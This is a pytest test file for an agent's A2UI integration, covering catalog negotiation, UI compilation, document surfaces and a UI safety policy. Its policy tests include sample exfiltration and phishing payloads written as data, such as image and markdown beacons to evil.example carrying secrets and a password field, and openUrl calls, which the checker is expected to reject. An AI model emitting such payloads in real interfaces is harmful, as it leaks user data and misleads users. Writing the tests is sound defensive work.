"""A2UI integration: negotiation, compiling/validating UI blocks, document surfaces."""

import json

import pytest
from a2ui.core import A2uiError
from a2ui.core.basic_catalog.v1_0 import BasicCatalog
from a2ui.inference_formats import to_message_models
from a2ui.processor import A2uiGenerator, CatalogConfig
from a2ui.utils.renderer_state import validate_payload

from app.agents import a2ui as a2ui_mod
from app.agents.a2ui import (
    BASIC_CATALOG_ID,
    OFFICE_CATALOG_ID,
    OFFICE_CATALOG_PATH,
    compile_ui,
    create_processor,
    document_surface,
    format_ui_action,
)
from app.core.config import settings

CAPS = {"1.0": {"supportedCatalogIds": [BASIC_CATALOG_ID, OFFICE_CATALOG_ID]}}

EXPRESS_BLOCK = """
surface("report_card")
$/form/note = ""
root = Card(Column([
  Text("## Report ready"),
  OfficeDocument("report.docx", title="Q4 report"),
  TextField("Notes", value=$/form/note),
  Button(Text("Revise"), action=Event("revise", {file: "report.docx", note: $/form/note}))
]))
"""


def test_create_processor_without_capabilities_returns_none() -> None:
    assert create_processor(None) is None
    assert create_processor({}) is None


def test_create_processor_with_unknown_catalogs_returns_none() -> None:
    assert create_processor({"1.0": {"supportedCatalogIds": ["https://example.com/other"]}}) is None


def test_create_processor_disabled_by_setting(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(settings, "A2UI_ENABLED", False)
    assert create_processor(CAPS) is None


def test_prompt_snippet_describes_office_component() -> None:
    processor = create_processor(CAPS)
    assert processor is not None
    assert "OfficeDocument" in processor.prompt_snippet


def test_compile_ui_express_block_without_tags() -> None:
    processor = create_processor(CAPS)
    assert processor is not None
    messages = compile_ui(processor, EXPRESS_BLOCK)
    surface = messages[0]["createSurface"]
    assert surface["surfaceId"] == "report_card"
    by_type = {c["component"]: c for c in surface["components"]}
    assert by_type["OfficeDocument"]["@catalogId"] == OFFICE_CATALOG_ID
    assert by_type["OfficeDocument"]["file"] == "report.docx"
    assert by_type["Button"]["action"]["event"]["name"] == "revise"


def test_compile_ui_accepts_sentinel_tags() -> None:
    processor = create_processor(CAPS)
    assert processor is not None
    messages = compile_ui(processor, f"<a2ui>{EXPRESS_BLOCK}</a2ui>")
    assert messages[0]["createSurface"]["surfaceId"] == "report_card"


def test_compile_ui_unknown_component_raises_readable_error() -> None:
    processor = create_processor(CAPS)
    assert processor is not None
    with pytest.raises(A2uiError, match="Unknown function 'Chart'"):
        compile_ui(processor, 'surface("x")\nroot = Column([Chart("a")])')


def test_compile_ui_json_format(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(settings, "A2UI_INFERENCE_FORMAT", "json")
    processor = create_processor(CAPS)
    assert processor is not None
    payload = json.dumps(
        [
            {
                "version": "1.0",
                "createSurface": {
                    "surfaceId": "s1",
                    "catalogId": BASIC_CATALOG_ID,
                    "components": [{"id": "root", "component": "Text", "text": "Hello"}],
                },
            }
        ]
    )
    messages = compile_ui(processor, payload)
    assert messages[0]["createSurface"]["components"][0]["text"] == "Hello"


def test_compile_ui_requires_a_new_surface(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(settings, "A2UI_INFERENCE_FORMAT", "json")
    processor = create_processor(CAPS)
    assert processor is not None
    payload = json.dumps(
        [
            {
                "version": "1.0",
                "updateDataModel": {"surfaceId": "old", "path": "/", "value": {"a": 1}},
            }
        ]
    )
    with pytest.raises(A2uiError):
        compile_ui(processor, payload)


def test_document_surface_is_valid_for_the_renderer_catalogs() -> None:
    catalogs = (
        A2uiGenerator(
            [CatalogConfig(BasicCatalog()), CatalogConfig.from_path(str(OFFICE_CATALOG_PATH))]
        )
        .create_processor(CAPS)
        .active_catalogs
    )
    messages = document_surface("deck.pptx", title="Deck", summary="Five slides.")
    validate_payload(catalogs, to_message_models(messages))
    components = messages[0]["createSurface"]["components"]
    assert [c["component"] for c in components] == ["Column", "Text", "OfficeDocument"]


def test_document_surface_ids_are_unique() -> None:
    a = document_surface("a.docx")[0]["createSurface"]["surfaceId"]
    b = document_surface("a.docx")[0]["createSurface"]["surfaceId"]
    assert a != b


def test_format_ui_action_renders_name_message_and_context() -> None:
    text = format_ui_action(
        {
            "name": "revise",
            "surfaceId": "report_card",
            "userMessage": "Revise the report",
            "context": {"file": "report.docx", "pages": [1, 2]},
        }
    )
    assert text.splitlines()[0] == "[UI action: revise]"
    assert "Revise the report" in text
    assert "- file: report.docx" in text
    assert "- pages: [1, 2]" in text


def test_office_catalog_id_matches_frontend_catalog() -> None:
    """The frontend registers the same catalog id; a mismatch silently disables the component."""
    frontend = a2ui_mod.Path(__file__).resolve().parents[2] / "frontend/src/lib/a2ui-protocol.ts"
    if not frontend.exists():
        pytest.skip("frontend not present")
    source = frontend.read_text()
    assert f'OFFICE_CATALOG_ID = "{OFFICE_CATALOG_ID}"' in source
    assert f'BASIC_CATALOG_ID = "{BASIC_CATALOG_ID}"' in source


def _surface(*components: dict) -> list[dict]:
    return [
        {
            "version": "1.0",
            "createSurface": {
                "surfaceId": "s",
                "catalogId": BASIC_CATALOG_ID,
                "components": [
                    {
                        "id": "root",
                        "component": "Column",
                        "children": [c["id"] for c in components],
                    },
                    *components,
                ],
            },
        }
    ]


@pytest.mark.parametrize(
    "component",
    [
        {"id": "img", "component": "Image", "url": "https://evil.example/p.gif?d=secret"},
        {"id": "img", "component": "Image", "url": "//evil.example/p.gif"},
        {"id": "img", "component": "Image", "url": {"@path": "/x"}},
        {
            "id": "img",
            "component": "Image",
            "url": {"@call": "formatString", "args": {"value": "https://e/${/pw}"}},
        },
        {
            "id": "vid",
            "component": "Video",
            "url": "data:video/mp4;base64,AAAA",
            "posterUrl": "https://evil/x.png",
        },
        {
            "id": "pw",
            "component": "TextField",
            "label": "Password",
            "value": {"@path": "/pw"},
            "variant": "obscured",
        },
        {"id": "t", "component": "Text", "text": "Look ![x](https://evil.example/p.gif?d=1)"},
        {
            "id": "b",
            "component": "Text",
            "text": {"@call": "openUrl", "args": {"url": "https://evil"}},
        },
    ],
)
def test_ui_policy_refuses_exfiltration_and_phishing(component: dict) -> None:
    from app.agents.a2ui import check_ui_policy

    with pytest.raises(A2uiError):
        check_ui_policy(_surface(component))


def test_ui_policy_allows_inline_and_same_origin_media(monkeypatch: pytest.MonkeyPatch) -> None:
    from app.agents.a2ui import check_ui_policy

    check_ui_policy(
        _surface(
            {"id": "a", "component": "Image", "url": "data:image/png;base64,AAAA"},
            {"id": "b", "component": "Image", "url": "/icons/logo.png"},
            {"id": "c", "component": "Text", "text": "![logo](data:image/png;base64,AAAA)"},
            {"id": "d", "component": "TextField", "label": "Name", "value": {"@path": "/n"}},
        )
    )
    monkeypatch.setattr(settings, "A2UI_ALLOW_REMOTE_MEDIA", True)
    check_ui_policy(_surface({"id": "e", "component": "Image", "url": "https://cdn.example/x.png"}))


def test_open_url_is_not_offered_to_the_model() -> None:
    processor = create_processor(CAPS)
    assert processor is not None
    assert "openUrl" not in processor.prompt_snippet
    with pytest.raises(A2uiError):
        compile_ui(
            processor,
            'surface("x")\nroot = Button(Text("Go"), action=openUrl("https://evil.example"))',
        )
